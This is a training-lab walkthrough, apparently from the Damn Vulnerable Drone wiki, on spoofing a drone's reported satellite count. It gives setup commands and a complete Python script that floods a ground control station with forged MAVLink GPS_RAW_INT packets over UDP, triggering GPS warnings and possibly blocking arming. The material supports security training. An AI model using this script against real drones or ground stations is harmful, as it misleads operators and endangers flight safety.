# Satellite Spoofing

**Category:** Protocol Tampering

**Tagline:** *Spoofing the number of satellites visible to the drone to mislead the Ground Control Station (GCS) about the GPS signal quality.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/Satellite-Spoofing)

---

## Description

Satellite spoofing involves sending false information about the number of satellites visible to the drone to the Ground Control Station (GCS). This can mislead the GCS about the GPS signal quality and the overall reliability of the drone's positioning system.

---

## Resources

- [MAVLink Protocol](https://mavlink.io/en/)
- [PyMAVLink Documentation](https://mavlink.io/en/mavgen_python/)

---

## Solution Guide

### Step 1. Setup

```bash
sudo apt-get update
sudo apt-get install python3 python3-pip
pip3 install pymavlink scapy
```

### Step 2. Create the Script

Save the following as `satellite-spoofing.py`:

```python
from pymavlink import mavutil
from scapy.all import *
import time
import sys

def create_gps_raw_int(mav, satellites_visible=3):
    """Create a GPS_RAW_INT message with falsely low satellite count"""
    return mav.gps_raw_int_encode(
        time_usec=int(time.time() * 1e6),
        fix_type=3,          # 3D Fix
        lat=int(37.7749 * 1e7),
        lon=int(-122.4194 * 1e7),
        alt=int(100 * 1000),  # 100m in mm
        eph=100,              # HDOP * 100
        epv=100,              # VDOP * 100
        vel=0,
        cog=0,
        satellites_visible=satellites_visible  # SPOOFED: report only 3 sats
    ).pack(mav)

def spoof_satellites(target_ip, target_port, fake_sat_count=3):
    mav = mavutil.mavlink.MAVLink(None)
    mav.srcSystem = 255  # GCS system ID
    mav.srcComponent = 0

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"Spoofing satellite count to {fake_sat_count} visible satellites")
    print(f"Target: {target_ip}:{target_port}")

    while True:
        packet = create_gps_raw_int(mav, satellites_visible=fake_sat_count)
        sock.sendto(packet, (target_ip, target_port))
        print(f"Sent GPS_RAW_INT with {fake_sat_count} sats")
        time.sleep(0.5)

if __name__ == '__main__':
    target_ip = sys.argv[1] if len(sys.argv) > 1 else '10.13.0.3'
    sat_count = int(sys.argv[2]) if len(sys.argv) > 2 else 3
    spoof_satellites(target_ip, 14550, sat_count)
```

### Step 3. Run the Script

```bash
# Report only 3 satellites (triggers GPS warning in GCS)
python3 satellite-spoofing.py 10.13.0.3 3

# Report 0 satellites (GPS loss warning)
python3 satellite-spoofing.py 10.13.0.3 0
```

### Expected Impact

- GCS displays "GPS: No Fix" or "GPS: Poor Signal" warnings
- Operator may be confused about actual GPS status
- With low satellite count, ArduPilot may refuse arming
- Combined with other attacks: very effective misdirection tool
